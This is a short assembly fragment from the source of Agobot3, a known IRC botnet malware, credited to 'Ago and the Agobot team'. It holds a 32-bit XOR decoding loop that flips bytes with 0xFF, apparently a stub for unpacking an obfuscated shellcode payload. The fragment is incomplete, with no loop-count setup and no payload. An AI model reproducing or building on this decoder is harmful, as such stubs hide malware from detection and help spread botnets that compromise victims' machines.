; Agobot3 - a modular IRC bot for Win32 / Linux
; Copyright (c) 2004 Ago and the Agobot team
BITS 32
ORG 0x0
xorloop:
	xor byte [ebx+0x0E], 0xFF
	inc ebx
	loop xorloop
